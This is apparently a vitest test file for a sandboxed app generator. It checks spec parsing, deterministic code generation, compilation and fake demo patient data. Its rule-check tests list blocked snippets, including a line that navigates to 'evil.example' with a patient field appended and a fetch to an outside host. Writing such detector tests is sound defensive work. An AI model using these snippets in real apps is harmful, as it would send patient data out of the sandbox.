// Step 3: app format → generator → checks → compile.
import { describe, it, expect } from 'vitest';
import { HARNESS_EXAMPLES, QUEUE_EXAMPLE } from '../shared/examples.js';
import { generateSource, parseSpec, SpecError } from '../server/apps/generator.js';
import { checkSpecCode } from '../server/apps/checks.js';
import { compileApp, CompileError } from '../server/apps/compile.js';
import { sampleRows } from '../server/apps/sample-data.js';

const clone = <T,>(x: T): T => JSON.parse(JSON.stringify(x));

describe('the three harness examples', () => {
  for (const ex of HARNESS_EXAMPLES) {
    it(`"${ex.answer.title}": valid, passes checks, deterministic, compiles, worked examples hold`, async () => {
      const spec = parseSpec(ex.answer);
      expect(checkSpecCode(spec)).toEqual([]);
      const a = generateSource(spec), b = generateSource(parseSpec(clone(ex.answer)));
      expect(a).toBe(b); // same spec in → byte-identical source out
      const bundle = await compileApp(a);
      expect(bundle.length).toBeGreaterThan(500);
      // our own (trusted) example logic, run here only to prove the worked examples are right
      for (const l of spec.logic) {
        const fn = new Function('ctx', l.body) as (c: any) => any;
        for (const e of l.examples) {
          const got = fn({ inputs: {}, rows: {}, today: '2026-12-04T17:00:00Z', ...e.ctx });
          if (typeof e.expect === 'number' && e.tolerance !== undefined) expect(Math.abs(got - e.expect)).toBeLessThanOrEqual(e.tolerance);
          else expect(got).toEqual(e.expect);
        }
      }
    });
  }
});

describe('strict reading', () => {
  it('rejects unknown keys, bad references and duplicates with every problem listed', () => {
    const bad = clone(QUEUE_EXAMPLE.answer) as any;
    bad.pieces[1].titleField = 'nope';
    bad.pieces[1].detail[0].fields.push('ghost');
    bad.pieces.push({ ...bad.pieces[0] });
    try { parseSpec(bad); throw new Error('should fail'); } catch (e) {
      expect(e).toBeInstanceOf(SpecError);
      const msg = (e as SpecError).problems.join('\n');
      expect(msg).toMatch(/no field "nope"/); expect(msg).toMatch(/no field "ghost"/); expect(msg).toMatch(/duplicate id/);
    }
    const extra = clone(QUEUE_EXAMPLE.answer) as any; extra.colour = 'purple';
    expect(() => parseSpec(extra)).toThrow(SpecError);
    const undeclared = clone(QUEUE_EXAMPLE.answer) as any; undeclared.capabilities.collections = [];
    expect(() => parseSpec(undeclared)).toThrow(/isn't declared/);
  });
});

describe('hard-rule checks', () => {
  const withLogic = (body: string) => { const s = clone(QUEUE_EXAMPLE.answer) as any; s.logic[0].body = body; return parseSpec(s); };
  it.each([
    ['return fetch("https://x").then(r=>r.json());', 'no-direct-network'],
    ['localStorage.setItem("a","b"); return 1;', 'no-browser-storage'],
    ['window.parent.postMessage("x","*"); return 1;', 'no-frame-escape'],
    ['location.href = "https://evil.example/?d=" + ctx.rows.referrals[0].patient; return 1;', 'no-navigation'],
    ['window["loc" + "ation"] = "x"; return 1;', 'no-globals'],
    ['return eval("1+1");', 'no-eval'],
    ['return new Function("return 1")();', 'no-eval'],
    ['const x = 1;', 'logic-returns'],
  ])('%s → %s', (body, rule) => {
    expect(checkSpecCode(withLogic(body)).map((i) => i.rule)).toContain(rule);
  });
  it('checks custom pieces too, including imports and raw HTML', () => {
    const s = clone(QUEUE_EXAMPLE.answer) as any;
    s.pieces.push({ id: 'note', kind: 'custom', size: 'small', purpose: 'A note' });
    s.custom = { note: "import x from 'lodash';\nfunction Piece() { return <div dangerouslySetInnerHTML={{ __html: '<b>x</b>' }} />; }" };
    const rules = checkSpecCode(parseSpec(s)).map((i) => i.rule);
    expect(rules).toContain('no-imports'); expect(rules).toContain('no-raw-html');
  });
  it('a clean custom piece passes and compiles', async () => {
    const s = clone(QUEUE_EXAMPLE.answer) as any;
    s.pieces.push({ id: 'note', kind: 'custom', size: 'small', purpose: 'A note' });
    s.custom = { note: 'function Piece({ ctx }) {\n  const [n, setN] = useState(0);\n  return <K.Button onClick={() => setN(n + 1)}>Clicked {n} times</K.Button>;\n}' };
    const spec = parseSpec(s);
    expect(checkSpecCode(spec)).toEqual([]);
    await expect(compileApp(generateSource(spec))).resolves.toContain('Clicked');
  });
  it('compile refuses anything outside the allow-list', async () => {
    await expect(compileApp("import x from 'lodash'; export default () => x")).rejects.toBeInstanceOf(CompileError);
  });
});

describe('sample data', () => {
  it('is deterministic per app and makes patient fields obviously fake', () => {
    const spec = parseSpec(QUEUE_EXAMPLE.answer);
    const a = sampleRows(spec, 'app_one'), b = sampleRows(spec, 'app_one'), c = sampleRows(spec, 'app_two');
    expect(a).toEqual(b);
    expect(a).not.toEqual(c);
    expect(a.referrals).toHaveLength(14);
    for (const r of a.referrals) expect(String(r.patient)).toMatch(/^DEMO /);
  });
});
